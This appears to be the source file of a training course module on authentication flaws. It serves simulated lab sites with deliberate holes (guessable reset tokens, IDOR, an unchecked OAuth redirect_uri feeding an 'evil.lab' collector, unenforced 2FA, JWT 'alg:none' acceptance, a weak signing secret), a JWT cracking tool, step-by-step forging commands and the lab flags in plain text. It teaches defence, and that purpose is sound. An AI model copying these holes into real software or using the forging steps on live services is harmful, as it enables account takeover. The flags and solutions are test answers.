/* Module 5: Authentication, sessions and access control. Same lab format as the
   earlier modules (see m01-linux.js). The two JWT labs are terminal labs that use
   REAL HMAC-SHA256 (src/lib/jwt.js): the tokens you forge and crack are genuine.
   The other four are simulated sites served by the handler functions below.
   Every flag is plain text here. Solve it in the lab, not in the source. */

import { escapeHtml, httpRequest, parseUrl } from '../../lib/net.js'
import { ShErr } from '../../lib/machine.js'
import { jwtSign, jwtDecode, jwtVerifyHS256, hmacSha256, bytesToB64url, strToBytes } from '../../lib/jwt.js'

const enc = encodeURIComponent
const FORM = { 'content-type': 'application/x-www-form-urlencoded' }

const page = (title, accent, inner) => `<!doctype html><html><head><meta charset="utf-8"><title>${title}</title>
<style>
body{font-family:system-ui,-apple-system,Segoe UI,sans-serif;margin:0;background:#f5f6f8;color:#1d2433}
header{background:${accent};color:#fff;padding:12px 24px;display:flex;gap:18px;align-items:center}
header b{font-size:18px} header a{color:#fff;opacity:.9;text-decoration:none;font-size:14px}
main{max-width:720px;margin:24px auto;padding:0 20px}
.card{background:#fff;border:1px solid #dde1e8;border-radius:8px;padding:18px 20px;margin-bottom:14px}
input,textarea{font:inherit;padding:7px 9px;border:1px solid #c3c9d4;border-radius:5px;box-sizing:border-box}
button{font:inherit;padding:7px 14px;border:0;border-radius:5px;background:${accent};color:#fff;cursor:pointer}
label{display:block;font-size:13px;color:#555;margin:10px 0 4px}
code{background:#eef1f5;padding:1px 5px;border-radius:4px;font-family:ui-monospace,monospace}
.err{background:#fff0f0;border:1px solid #e9b4b4;color:#8a1f1f;padding:10px 12px;border-radius:6px;font-family:ui-monospace,monospace;font-size:13px;white-space:pre-wrap}
.ok{background:#effaf1;border:1px solid #a9d8b2;color:#1d5b2a;padding:10px 12px;border-radius:6px}
.flag{background:#fff8e6;border:1px solid #e7cf86;color:#7a5600;padding:10px 12px;border-radius:6px;font-family:ui-monospace,monospace}
.muted{color:#777;font-size:13px}
table{border-collapse:collapse;width:100%} td,th{border:1px solid #e2e6ec;padding:7px 10px;text-align:left}
</style></head><body>${inner}</body></html>`

const notFound = () => ({ status: 404, body: '<h1>404 Not Found</h1>' })

/* =========================================================================
   Lab (lesson 2): broken authentication, a guessable password-reset token
   ========================================================================= */

function luminaState(net) {
  if (!net.state.lumina) {
    net.state.lumina = {
      users: {
        'demo@lumina.lab': { password: 'demo1234', name: 'Demo User', role: 'user' },
        'admin@lumina.lab': { password: 'Jq7!r-provisioned-at-setup', name: 'Site Admin', role: 'admin' },
      },
      sessions: {},
      counter: 4815, // the global reset-token counter. this is the bug.
      resets: {}, // token -> email
    }
  }
  return net.state.lumina
}

const luminaShell = (inner, who) => page('Lumina CMS', '#3949ab', `
<header><b>Lumina</b><span>Content Platform</span>${who ? `<a href="/login">Sign out</a>` : '<a href="/login">Sign in</a>'}<a href="/forgot">Forgot password</a></header>
<main>${inner}</main>`)

function luminaDashboard(st, email) {
  const u = st.users[email]
  const adminBox = u.role === 'admin'
    ? `<div class="flag">Admin control panel unlocked. License key: <b>FLAG{reset_tokens_must_be_unguessable}</b></div>`
    : `<p class="muted">You are signed in as a standard user. The admin control panel is restricted.</p>`
  return luminaShell(`<div class="card"><h2 style="margin-top:0">Welcome back, ${escapeHtml(u.name)}</h2>
<p>Account: <b>${escapeHtml(email)}</b> &middot; Role: <b>${escapeHtml(u.role)}</b></p>${adminBox}</div>`, email)
}

function luminaHandler(req, net) {
  const st = luminaState(net)
  const who = st.sessions[req.cookies.sid]

  if (req.path === '/' || req.path === '/login') {
    if (req.method === 'POST') {
      const email = (req.form.email || '').trim().toLowerCase()
      const u = st.users[email]
      if (!u || u.password !== req.form.password) {
        return { status: 401, body: luminaShell('<div class="card"><div class="err">Wrong email or password.</div><p><a href="/login">Try again</a></p></div>') }
      }
      const sid = 'sess-' + Math.random().toString(16).slice(2, 12)
      st.sessions[sid] = email
      return { status: 200, cookies: { sid: { value: sid, httpOnly: true } }, body: luminaDashboard(st, email) }
    }
    if (who) return luminaDashboard(st, who)
    return luminaShell(`<div class="card"><h2 style="margin-top:0">Sign in</h2>
<form method="POST" action="/login"><label for="e">Email</label><input id="e" name="email" style="width:100%">
<label for="p">Password</label><input id="p" name="password" type="password" style="width:100%">
<p><button>Sign in</button></p></form>
<p class="muted">Your own test account: <code>demo@lumina.lab</code> / <code>demo1234</code></p></div>`)
  }

  if (req.path === '/forgot') {
    if (req.method === 'POST') {
      const email = (req.form.email || '').trim().toLowerCase()
      const token = ++st.counter // sequential, shared across all accounts
      if (st.users[email]) st.resets[token] = email
      // We simulate "check your email" only for the account you actually own.
      const inbox = email === 'demo@lumina.lab'
        ? `<div class="ok">A reset link was sent to your inbox:<br><code>/reset?token=${token}</code></div>`
        : `<p class="muted">If an account exists for that address, we've emailed a reset link.</p>`
      return luminaShell(`<div class="card"><h2 style="margin-top:0">Password reset requested</h2>${inbox}<p><a href="/forgot">Request another</a></p></div>`)
    }
    return luminaShell(`<div class="card"><h2 style="margin-top:0">Forgot your password?</h2>
<form method="POST" action="/forgot"><label for="e">Account email</label><input id="e" name="email" style="width:100%">
<p><button>Email me a reset link</button></p></form></div>`)
  }

  if (req.path === '/reset') {
    const token = (req.query.token || req.form.token || '').trim()
    if (req.method === 'POST' || req.form.password || req.query.password) {
      const email = st.resets[token]
      if (!email) return { status: 400, body: luminaShell('<div class="card"><div class="err">That reset token is invalid or has expired.</div></div>') }
      st.users[email].password = req.form.password || req.query.password
      delete st.resets[token]
      return luminaShell(`<div class="card"><div class="ok">Password updated for <b>${escapeHtml(email)}</b>. You can sign in now.</div><p><a href="/login">Sign in</a></p></div>`)
    }
    return luminaShell(`<div class="card"><h2 style="margin-top:0">Choose a new password</h2>
<form method="POST" action="/reset"><input type="hidden" name="token" value="${escapeHtml(token)}">
<label for="p">New password</label><input id="p" name="password" type="password" style="width:100%">
<p><button>Set password</button></p></form>
<p class="muted">Resetting the account for token <code>${escapeHtml(token)}</code>.</p></div>`)
  }

  return notFound()
}

/* =========================================================================
   Lab (lesson 4): IDOR, broken object-level authorization on invoices
   ========================================================================= */

function billboxState(net) {
  if (!net.state.billbox) {
    net.state.billbox = {
      users: { alice: { password: 'alice123', name: 'Alice Ng' } },
      sessions: {},
      invoices: {
        'INV-1050': { owner: 'alice', to: 'Alice Ng', amount: '$42.00', line: 'Pro plan, October', note: '' },
        'INV-1051': { owner: 'alice', to: 'Alice Ng', amount: '$42.00', line: 'Pro plan, November', note: '' },
        'INV-1032': { owner: 'maria', to: 'Maria Flores', amount: '$42.00', line: 'Pro plan, November', note: '' },
        'INV-1007': { owner: 'raj', to: 'Raj Patel', amount: '$129.00', line: 'Team plan, November', note: '' },
        'INV-1001': { owner: 'founders', to: 'Acme Group (internal)', amount: '$0.00', line: 'Founder equity grant (confidential)', note: 'Internal reference: FLAG{the_server_forgot_to_check_ownership}' },
      },
    }
  }
  return net.state.billbox
}

const billboxShell = (inner, who) => page('Billbox', '#00796b', `
<header><b>Billbox</b><span>Invoicing</span>${who ? `<a href="/invoices">My invoices</a><a href="/logout">Sign out</a>` : '<a href="/">Sign in</a>'}</header>
<main>${inner}</main>`)

function billboxHandler(req, net) {
  const st = billboxState(net)
  const who = st.sessions[req.cookies.sid]

  if (req.path === '/' || req.path === '/login') {
    if (req.method === 'POST') {
      const u = st.users[req.form.username]
      if (!u || u.password !== req.form.password) {
        return { status: 401, body: billboxShell('<div class="card"><div class="err">Invalid credentials.</div><p><a href="/">Try again</a></p></div>') }
      }
      const sid = 'bb-' + Math.random().toString(16).slice(2, 12)
      st.sessions[sid] = req.form.username
      return { status: 200, cookies: { sid: { value: sid, httpOnly: true } }, body: billboxInvoiceList(st, req.form.username) }
    }
    if (who) return billboxInvoiceList(st, who)
    return billboxShell(`<div class="card"><h2 style="margin-top:0">Sign in</h2>
<form method="POST" action="/login"><label for="u">Username</label><input id="u" name="username" style="width:100%">
<label for="p">Password</label><input id="p" name="password" type="password" style="width:100%">
<p><button>Sign in</button></p></form>
<p class="muted">Your account: <code>alice</code> / <code>alice123</code></p></div>`)
  }

  if (req.path === '/logout') { delete st.sessions[req.cookies.sid]; return { redirect: '/' } }

  if (req.path === '/invoices') {
    if (!who) return { status: 401, body: billboxShell('<div class="card"><div class="err">Please sign in.</div></div>') }
    return billboxInvoiceList(st, who)
  }

  if (req.path.startsWith('/invoices/')) {
    // the bug: we check that you are LOGGED IN, but not that the invoice is YOURS
    if (!who) return { status: 401, body: billboxShell('<div class="card"><div class="err">Please sign in.</div></div>') }
    const id = req.path.slice('/invoices/'.length)
    const inv = st.invoices[id]
    if (!inv) return { status: 404, body: billboxShell(`<div class="card"><div class="err">No invoice ${escapeHtml(id)}.</div></div>`, who) }
    return billboxShell(`<div class="card"><h2 style="margin-top:0">${escapeHtml(id)}</h2>
<table><tr><th>Billed to</th><td>${escapeHtml(inv.to)}</td></tr>
<tr><th>Amount</th><td>${escapeHtml(inv.amount)}</td></tr>
<tr><th>Line item</th><td>${escapeHtml(inv.line)}</td></tr>
${inv.note ? `<tr><th>Notes</th><td>${escapeHtml(inv.note)}</td></tr>` : ''}</table>
<p class="muted"><a href="/invoices">Back to my invoices</a></p></div>`, who)
  }

  return notFound()
}

function billboxInvoiceList(st, who) {
  const mine = Object.entries(st.invoices).filter(([, inv]) => inv.owner === who)
  return billboxShell(`<div class="card"><h2 style="margin-top:0">Your invoices</h2>
<table><tr><th>Invoice</th><th>Amount</th><th>Description</th></tr>
${mine.map(([id, inv]) => `<tr><td><a href="/invoices/${id}">${id}</a></td><td>${escapeHtml(inv.amount)}</td><td>${escapeHtml(inv.line)}</td></tr>`).join('')}</table>
<p class="muted">Signed in as <b>${escapeHtml(who)}</b>. Open an invoice to see its detail.</p></div>`, who)
}

/* =========================================================================
   Lab (lesson 5): OAuth, an unvalidated redirect_uri leaks the auth code
   ========================================================================= */

const SSO_HOST = 'sso.acme.lab'
const EVIL_HOST = 'evil.lab'
const REGISTERED_REDIRECT = 'http://app.acme.lab/callback'

function oauthState(net) {
  if (!net.state.oauth) {
    net.state.oauth = {
      ssoSessions: { 'dana-sess': 'dana' }, // Dana (a colleague) is signed in to the IdP
      codes: {}, // code -> { user, redirect_uri, used }
      codeSeq: 7000,
    }
  }
  return net.state.oauth
}

function buildRedirect(redirectUri, params) {
  const qs = Object.entries(params).filter(([, v]) => v != null && v !== '').map(([k, v]) => `${k}=${enc(v)}`).join('&')
  return redirectUri + (redirectUri.includes('?') ? '&' : '?') + qs
}

/* The authorization server. The vulnerability: redirect_uri is echoed back
   without being checked against the client's registered value. */
function ssoHandler(req, net) {
  const st = oauthState(net)
  const user = st.ssoSessions[req.cookies.sso_session]

  if (req.path === '/' ) {
    return page('Acme SSO', '#512da8', `<header><b>Acme SSO</b><span>Identity Provider</span></header>
<main><div class="card"><h2 style="margin-top:0">Acme single sign-on</h2>
<p class="muted">Apps send users here to <code>/authorize</code>. After sign-in we redirect back to the app's <code>redirect_uri</code> with a one-time <code>code</code>.</p></div></main>`)
  }

  if (req.path === '/login') {
    const next = req.query.next || req.form.next || '/'
    if (req.method === 'POST') {
      // demo IdP: any credentials sign you in as "you"
      st.ssoSessions['you-sess'] = 'you'
      return { redirect: next, cookies: { sso_session: { value: 'you-sess', httpOnly: true } } }
    }
    return page('Acme SSO', '#512da8', `<header><b>Acme SSO</b><span>Sign in</span></header>
<main><div class="card"><h2 style="margin-top:0">Sign in to Acme SSO</h2>
<form method="POST" action="/login"><input type="hidden" name="next" value="${escapeHtml(next)}">
<label>Email</label><input name="email" style="width:100%" value="you@acme.lab">
<label>Password</label><input name="password" type="password" style="width:100%">
<p><button>Sign in</button></p></form>
<p class="muted">Demo IdP: any password works, you sign in as <code>you</code>.</p></div></main>`)
  }

  if (req.path === '/authorize') {
    const { redirect_uri, state, client_id } = req.query
    if (!redirect_uri) return { status: 400, body: '<h1>400</h1><p>missing redirect_uri</p>' }
    if (!user) {
      const qs = Object.entries(req.query).map(([k, v]) => `${k}=${enc(v)}`).join('&')
      return { redirect: '/login?next=' + enc('/authorize?' + qs) }
    }
    // BUG: no check that redirect_uri matches the client's registered URI.
    const code = 'code_' + (++st.codeSeq)
    st.codes[code] = { user, redirect_uri, client_id, used: false }
    return { redirect: buildRedirect(redirect_uri, { code, state }) }
  }

  if (req.path === '/token' && req.method === 'POST') {
    const rec = st.codes[req.form.code]
    if (!rec || rec.used) return { status: 400, body: { error: 'invalid_grant' } }
    rec.used = true
    return { body: { access_token: 'at_' + rec.user + '_' + Math.random().toString(16).slice(2, 10), token_type: 'Bearer', user: rec.user } }
  }

  return notFound()
}

/* The legitimate client app, including a helpdesk that a signed-in colleague
   (Dana) uses to open links users report (the "victim clicks the link" step). */
async function appHandler(req, net) {
  const st = oauthState(net)

  if (req.path === '/' || req.path === '/home') {
    const signIn = `http://${SSO_HOST}/authorize?client_id=acme-webapp&response_type=code&redirect_uri=${enc(REGISTERED_REDIRECT)}&state=s_${Math.random().toString(16).slice(2, 8)}`
    return page('Acme Dashboard', '#1565c0', `<header><b>Acme</b><span>Dashboard</span><a href="/helpdesk">Helpdesk</a></header>
<main><div class="card"><h2 style="margin-top:0">Welcome to Acme</h2>
<p>Sign in with the company identity provider:</p>
<p><a href="${signIn}"><button>Sign in with Acme SSO</button></a></p>
<p class="muted">The button sends you to <code>${SSO_HOST}/authorize</code> with this app's <code>redirect_uri</code>. Watch the <b>Network</b> tab to see the <code>code</code> come back.</p></div></main>`)
  }

  if (req.path === '/callback') {
    const code = req.query.code || ''
    return page('Acme Dashboard', '#1565c0', `<header><b>Acme</b><span>Dashboard</span></header>
<main><div class="card"><h2 style="margin-top:0">Signed in</h2>
<p>The app received authorization code <code>${escapeHtml(code)}</code> and would now exchange it at <code>/token</code> for an access token.</p></div></main>`)
  }

  if (req.path === '/helpdesk') {
    if (req.method === 'POST') {
      const link = (req.form.url || '').trim()
      const u = link ? parseUrl(link) : null
      if (!u || !/^https?$/.test(u.scheme)) {
        return appHelpdeskPage('<div class="err">That does not look like a web link.</div>')
      }
      const result = await danaOpens(net, link)
      let reply
      if (result.flag) {
        reply = `<div class="ok">Dana opened your link while signed in to Acme SSO. (Behind the scenes: ${escapeHtml(result.flag)})</div>`
      } else if (result.error) {
        reply = `<div class="err">Dana's browser could not open that: ${escapeHtml(result.error)}</div>`
      } else {
        reply = `<p>Thanks! Dana opened your link. She didn't notice anything unusual. Final page: <code>${escapeHtml(result.final || '')}</code></p>`
      }
      return appHelpdeskPage(reply)
    }
    return appHelpdeskPage('')
  }

  return notFound()
}

function appHelpdeskPage(reply) {
  return page('Acme Helpdesk', '#1565c0', `<header><b>Acme</b><span>Helpdesk</span><a href="/">Dashboard</a></header>
<main><div class="card"><h2 style="margin-top:0">Report a broken link</h2>
<p>Seeing an error on a page? Paste the link and our support engineer <b>Dana</b> (who stays signed in to Acme SSO) will open it to reproduce the problem.</p>
${reply}
<form method="POST" action="/helpdesk"><label>Link</label><input name="url" placeholder="http://..." style="width:100%">
<p><button>Send to Dana</button></p></form></div></main>`)
}

/* Dana's browser: follows redirects, attaching her Acme-SSO cookie only to the
   SSO host, exactly as a real browser attaches cookies by origin. */
async function danaOpens(net, startUrl) {
  let url = startUrl
  for (let hop = 0; hop < 6; hop++) {
    const u = parseUrl(url)
    if (!u) return { error: 'bad URL' }
    const cookies = u.host === SSO_HOST ? { sso_session: 'dana-sess' } : {}
    let res
    try { res = await httpRequest(net, { method: 'GET', url, cookies, from: 'dana-browser' }) } catch (e) { return { error: e.message } }
    if (res.headers.location && res.status >= 300 && res.status < 400) {
      url = /^https?:\/\//i.test(res.headers.location) ? res.headers.location : `${u.scheme}://${u.host}${res.headers.location.startsWith('/') ? '' : '/'}${res.headers.location}`
      continue
    }
    // reached a terminal page; if it was our attacker server grabbing a code, it emitted the flag
    return { final: url, flag: net.state.oauth && net.state.oauth.lastFlag }
  }
  return { final: url }
}

/* The attacker's own server. When a victim's auth code is redirected here, we
   log it as proof the code leaked out of the SSO flow. */
function evilHandler(req, net) {
  const st = oauthState(net)
  if (req.path === '/grab') {
    const code = req.query.code || ''
    const rec = st.codes[code]
    if (!code) return page('evil.lab', '#b71c1c', `<header><b>evil.lab</b><span>collector</span></header><main><div class="card">Waiting for an authorization code to arrive at <code>/grab?code=...</code></div></main>`)
    if (rec && rec.user !== 'you') {
      const flag = 'FLAG{redirect_uri_must_be_an_allowlist}'
      net.state.oauth.lastFlag = flag
      const msg = `A one-time authorization code for user "${rec.user}" was delivered to evil.lab (code=${code}). It can be exchanged at ${SSO_HOST}/token for her access token. ${flag}`
      net.emit('notice', msg)
      return page('evil.lab', '#b71c1c', `<header><b>evil.lab</b><span>collector</span></header>
<main><div class="card"><h2 style="margin-top:0">Code captured</h2><div class="flag">${escapeHtml(msg)}</div></div></main>`)
    }
    return page('evil.lab', '#b71c1c', `<header><b>evil.lab</b><span>collector</span></header>
<main><div class="card"><h2 style="margin-top:0">Got a code, but it's your own</h2>
<p>You received an authorization code for user <b>${escapeHtml(rec ? rec.user : 'unknown')}</b>. That's your own session. To prove the attack you need to capture <i>someone else's</i> code.</p></div></main>`)
  }
  return page('evil.lab', '#b71c1c', `<header><b>evil.lab</b></header><main><div class="card">Attacker-controlled host.</div></main>`)
}

/* =========================================================================
   Lab (lesson 6): a 2FA gate the server never actually enforces
   ========================================================================= */

function sentinelState(net) {
  if (!net.state.sentinel) {
    net.state.sentinel = {
      users: { 'j.okafor@sentinel.lab': { password: 'autumn2023', name: 'Jola Okafor' } },
      sessions: {}, // sid -> { user, mfa: bool }
      totp: '408231', // the code only the real phone has
    }
  }
  return net.state.sentinel
}

const sentinelShell = (inner) => page('Sentinel Console', '#37474f', `
<header><b>Sentinel</b><span>Admin Console</span></header><main>${inner}</main>`)

function sentinelHandler(req, net) {
  const st = sentinelState(net)
  const sess = st.sessions[req.cookies.sid]

  if (req.path === '/' || req.path === '/login') {
    if (req.method === 'POST') {
      const u = st.users[(req.form.email || '').trim().toLowerCase()]
      if (!u || u.password !== req.form.password) {
        return { status: 401, body: sentinelShell('<div class="card"><div class="err">Wrong email or password.</div></div>') }
      }
      const sid = 'sn-' + Math.random().toString(16).slice(2, 12)
      // the session is created fully usable; the 2FA step below never gets to change that
      st.sessions[sid] = { user: req.form.email.trim().toLowerCase(), mfa: false }
      return {
        status: 200,
        cookies: { sid: { value: sid, httpOnly: true } },
        body: sentinelShell(`<div class="card"><h2 style="margin-top:0">Two-factor authentication</h2>
<p>Enter the 6-digit code from your authenticator app to finish signing in.</p>
<form method="POST" action="/verify"><label>Authentication code</label><input name="code" inputmode="numeric" style="width:160px">
<p><button>Verify</button></p></form>
<p class="muted">Step 2 of 2. Your session cookie is already set.</p></div>`),
      }
    }
    return sentinelShell(`<div class="card"><h2 style="margin-top:0">Sign in</h2>
<form method="POST" action="/login"><label>Email</label><input name="email" style="width:100%">
<label>Password</label><input name="password" type="password" style="width:100%">
<p><button>Continue</button></p></form></div>`)
  }

  if (req.path === '/verify') {
    if (!sess) return { status: 401, body: sentinelShell('<div class="card"><div class="err">No session.</div></div>') }
    if (req.method === 'POST') {
      if (req.form.code !== st.totp) {
        return { status: 401, body: sentinelShell('<div class="card"><div class="err">Incorrect code. Try again.</div></div>') }
      }
      sess.mfa = true
      return { redirect: '/dashboard' }
    }
    return { redirect: '/' }
  }

  if (req.path === '/dashboard') {
    // the bug: this checks that you have a session, but never that sess.mfa === true
    if (!sess) return { status: 401, body: sentinelShell('<div class="card"><div class="err">Please sign in.</div></div>') }
    return sentinelShell(`<div class="card"><h2 style="margin-top:0">Admin console</h2>
<p>Signed in as <b>${escapeHtml(sess.user)}</b>.</p>
<div class="flag">Production database password: <b>FLAG{a_2fa_page_is_not_2fa}</b></div>
<p class="muted">${sess.mfa ? 'Second factor verified.' : 'Second factor NOT verified, yet here you are.'}</p></div>`)
  }

  return notFound()
}

/* =========================================================================
   Terminal-lab helper tools (lessons 1 and 3)
   ========================================================================= */

/* The identity service for lesson 1. Issues a real HS256 session JWT, but
   trusts the token's own "alg" header, so an "alg":"none" token with no
   signature is accepted. */
const ID_SECRET = 'L0ng-Rand0m-Server-Key-9f2a7c41e8'
function idServiceHandler(req) {
  if (req.path === '/' || (req.path === '/login' && req.method !== 'POST')) {
    return { headers: { 'content-type': 'text/plain' }, body: 'id.acme.lab\nPOST /login (user, pass)  -> sets a session cookie (a JWT)\nGET  /dashboard            -> shows your account; admins see the flag\n' }
  }
  if (req.path === '/login' && req.method === 'POST') {
    const token = jwtSign({ user: req.form.user || 'guest', role: 'user' }, ID_SECRET)
    return { headers: { 'content-type': 'text/plain' }, cookies: { session: { value: token } }, body: `Signed in as ${req.form.user || 'guest'}. Your session cookie was set.\n` }
  }
  if (req.path === '/dashboard') {
    const token = req.cookies.session
    if (!token) return { status: 401, headers: { 'content-type': 'text/plain' }, body: 'No session cookie.\n' }
    let header, payload
    try { ({ header, payload } = jwtDecode(token)) } catch { return { status: 400, headers: { 'content-type': 'text/plain' }, body: 'Malformed token.\n' } }
    let ok
    if (header.alg === 'none') ok = true // BUG: trust a token that says it isn't signed
    else if (header.alg === 'HS256') ok = jwtVerifyHS256(token, ID_SECRET)
    else ok = false
    if (!ok) return { status: 401, headers: { 'content-type': 'text/plain' }, body: 'Invalid token signature.\n' }
    if (payload.role === 'admin') {
      return { headers: { 'content-type': 'text/plain' }, body: `Welcome, admin ${payload.user}.\nAdmin dashboard: FLAG{alg_none_means_no_signature}\n` }
    }
    return { headers: { 'content-type': 'text/plain' }, body: `Signed in as ${payload.user} (role: ${payload.role}). The admin dashboard is restricted.\n` }
  }
  return { status: 404, headers: { 'content-type': 'text/plain' }, body: 'not found\n' }
}

/* The API for lesson 3. Signs tokens with a WEAK secret and verifies them
   correctly; the whole attack is cracking the secret offline. */
const API_SECRET = 'gandalf'
function apiHandler(req) {
  if (req.path === '/' || (req.path === '/login' && req.method !== 'POST')) {
    return { headers: { 'content-type': 'text/plain' }, body: 'api.acme.lab\nPOST /login (user, pass)                  -> returns an HS256 token\nGET  /admin  (Authorization: Bearer ...)  -> admin only\n' }
  }
  if (req.path === '/login' && req.method === 'POST') {
    const users = { alice: 'alice123' }
    if (users[req.form.user] !== req.form.pass) {
      return { status: 401, headers: { 'content-type': 'text/plain' }, body: 'invalid credentials\n' }
    }
    const token = jwtSign({ user: req.form.user, role: 'user' }, API_SECRET)
    return { headers: { 'content-type': 'text/plain' }, body: token }
  }
  if (req.path === '/admin') {
    const auth = req.headers.authorization || ''
    const token = auth.replace(/^Bearer\s+/i, '')
    if (!token) return { status: 401, headers: { 'content-type': 'text/plain' }, body: 'missing bearer token\n' }
    let payload
    try {
      const d = jwtDecode(token)
      if (d.header.alg !== 'HS256' || !jwtVerifyHS256(token, API_SECRET)) {
        return { status: 401, headers: { 'content-type': 'text/plain' }, body: 'bad token\n' }
      }
      payload = d.payload
    } catch { return { status: 400, headers: { 'content-type': 'text/plain' }, body: 'malformed token\n' } }
    if (payload.role !== 'admin') return { status: 403, headers: { 'content-type': 'text/plain' }, body: `forbidden: ${payload.user} is not an admin\n` }
    return { headers: { 'content-type': 'text/plain' }, body: `admin access granted to ${payload.user}: FLAG{weak_secrets_crack_in_seconds}\n` }
  }
  return { status: 404, headers: { 'content-type': 'text/plain' }, body: 'not found\n' }
}

/* a `jwt` command-line tool for the lesson-3 workstation (decode / crack / sign),
   standing in for real tools like jwt_tool or hashcat + a signing script. */
function jwtTool(c, a) {
  const sub = a[0]
  if (sub === 'decode') {
    const d = jwtDecode(a[1] || '')
    return `header:  ${JSON.stringify(d.header)}\npayload: ${JSON.stringify(d.payload)}`
  }
  if (sub === 'sign') {
    const secret = a[1]
    let payload
    try { payload = JSON.parse(a[2]) } catch { throw new ShErr('sign: payload must be valid JSON') }
    return jwtSign(payload, secret)
  }
  if (sub === 'crack') {
    const token = a[1]
    const wordlist = a[2]
    if (!token || !wordlist) throw new ShErr('usage: jwt crack <token> <wordlist>')
    const { signingInput, signature } = jwtDecode(token)
    const words = c.read(wordlist).split('\n').map((w) => w.trim()).filter(Boolean)
    for (const w of words) {
      if (bytesToB64url(hmacSha256(strToBytes(w), strToBytes(signingInput))) === signature) return w
    }
    throw new ShErr('no secret in the wordlist matched the signature')
  }
  throw new ShErr('usage: jwt decode|crack|sign ...')
}

const WORDLIST = ['123456', 'password', 'secret', 'changeme', 'letmein', 'qwerty', 'admin', 'jwt', 'supersecret', 'gandalf', 'dragon', 'monkey', 'welcome', 'key', 'token'].join('\n') + '\n'

/* ========================================================================= */

export const m05 = {
  id: 'm05-authn',
  num: 5,
  status: 'ready',
  level: 'Intermediate',
  title: 'Authentication, Sessions and Access Control',
  summary: 'How logins, tokens and permission checks are built, and the specific ways each one fails: forged tokens, guessable resets, cracked JWT secrets, IDOR, OAuth redirects and skippable 2FA.',
  intro: `[[authentication|Authentication]] asks *who are you?*; [[authorization|authorization]] asks *what are you allowed to do?* Almost every serious web breach is a failure of one or the other. This module takes the mechanisms you ship every day ([[session|session]] [[cookie|cookies]], JWTs, password resets, OAuth logins, 2FA, per-object permission checks) and shows exactly where each one breaks.

Two labs are **terminal** labs on an attacker workstation: you'll decode and forge [[jwt|JSON Web Tokens]] with [[curl|\`curl\`]] and \`base64\`, and crack a weak [[signing-secret|signing secret]] with a small \`jwt\` tool. The tokens are **real**, signed with genuine [[hmac|HMAC]]-SHA256, so the attacks are the real ones, not a simulation. The other four are simulated sites in the in-page browser.`,
  lessons: [
    /* ------------------------------------------------------------------ 1 */
    {
      id: 'sessions',
      title: 'Sessions, cookies and JWTs',
      summary: 'Server sessions vs stateless tokens, and why a token you can read is a token you might rewrite.',
      minutes: 25,
      body: `
## The problem every web app has to solve

[[http|HTTP]] is [[stateless|stateless]]: each request arrives with no memory of the last. After a user logs in, every later request has to re-prove *who* it is. There are two dominant designs, and they put the "source of truth" in different places.

## Server-side sessions

The server generates a long random **[[session-id|session ID]]**, stores the real data (user id, roles, [[csrf-token|CSRF token]]) in its own memory or database, and sends only the ID to the browser in a [[cookie|cookie]]:

\`\`\`http
Set-Cookie: sid=9fQ2...; HttpOnly; Secure; SameSite=Lax
\`\`\`

The cookie is just an opaque pointer. The client can't read or change the [[session|session]] contents, because they never leave the server. To revoke a session you delete it server-side. The cost is that the server must store and look up session state.

## Stateless tokens (JWT)

A **[[jwt|JSON Web Token]]** flips this around: the server puts the [[claims|claims]] *in the token itself*, signs it, and keeps nothing. A JWT is three [[base64|base64url]] parts joined by dots:

\`\`\`
eyJhbGciOiJIUzI1NiJ9 . eyJ1c2VyIjoiYWxpY2UiLCJyb2xlIjoidXNlciJ9 . 3nF...sig
    header (alg/typ)         payload (the claims)                   signature
\`\`\`

Base64url is **encoding, not encryption**. Anyone can decode the header and [[payload|payload]] and read every claim. Try it: \`echo <payload> | base64 -d\`. What stops a user from *changing* \`role\` to \`admin\` is only the **signature**, which is computed over \`header.payload\` with a secret ([[hmac|HMAC]]) or a [[asymmetric|private key]] (RSA/ECDSA). Change one byte of the payload and the signature no longer matches, *if the server checks it.*

| | Server session | JWT |
|---|---|---|
| Source of truth | Server store | The token itself |
| Can the client read the contents? | No (opaque id) | **Yes** (base64) |
| Revoke immediately? | Yes (delete it) | Hard: valid until it expires |
| What protects integrity? | Secrecy of the random id | The signature |
| Classic failure | Predictable / stolen id | Signature not (properly) verified |

## The failure this lesson attacks: trusting the header

A JWT's header names the algorithm: \`{"alg":"HS256"}\`. Early libraries made a catastrophic choice: they let the **token** tell the server how to verify it. So a token with [[alg-none|\`{"alg":"none"}\`]] and an empty signature means "no signature to check", and a naive verifier says "great, nothing to verify, valid!". An attacker just:

1. decodes the payload,
2. edits \`role\` to \`admin\`,
3. sets the header to \`{"alg":"none"}\` and drops the signature,
4. sends \`header.payload.\` (note the trailing dot, empty signature).

No secret needed. The next lesson does the harder version, where the server *does* verify but the secret is weak.

## Doing it by hand

A JWT is just text. With the shell's \`base64\` you can read and build the parts:

\`\`\`
echo -n '{"alg":"none","typ":"JWT"}'      | base64   # the header
echo -n '{"user":"guest","role":"admin"}' | base64   # the payload
# token = <header>.<payload>.   (trailing dot = empty signature)
curl http://id.acme.lab/dashboard -b "session=<header>.<payload>."
\`\`\`

## The fix

- **Pin the algorithm server-side.** Never read \`alg\` from the token to decide how to verify. Call \`jwt.verify(token, key, { algorithms: ['HS256'] })\` and reject everything else, \`none\` included.
- **Prefer opaque server sessions** for browser apps unless you specifically need stateless tokens (multiple services, no shared session store). They're easy to revoke and leak nothing.
- **Keep secrets out of a JWT.** The payload is readable; never put passwords or [[pii|PII]] in it.
- **Short lifetimes + [[refresh-token|refresh tokens]]**, and a server-side deny-list for logout, because you can't un-issue a JWT.
`,
      challenge: {
        type: 'terminal',
        title: 'Lab: forge an unsigned session token',
        brief: `You're on an attacker workstation with \`curl\` and \`base64\`. The service at **http://id.acme.lab** hands out a JWT session cookie when you log in, and its admin dashboard holds the flag.

Log in as \`guest\`, read your token, and forge one that makes you an admin. The server trusts whatever algorithm the token's header claims.`,
        flag: 'FLAG{alg_none_means_no_signature}',
        hints: [
          'Log in and look at the cookie: `curl -i http://id.acme.lab/login -d "user=guest&pass=guest"`. Decode the middle part of the token with `echo <payload> | base64 -d`. See the `role` claim?',
          'You can\'t re-sign with HS256 (you don\'t have the key). But the server accepts `{"alg":"none"}` with no signature. Build the two parts with `base64` and join them with dots, ending in a trailing dot.',
          'H=$(echo -n \'{"alg":"none","typ":"JWT"}\' | base64) ; P=$(echo -n \'{"user":"guest","role":"admin"}\' | base64) ; then `curl http://id.acme.lab/dashboard -b "session=$H.$P."`',
        ],
        solution: `
\`\`\`
# 1. log in and capture the issued token
curl -i http://id.acme.lab/login -d "user=guest&pass=guest"
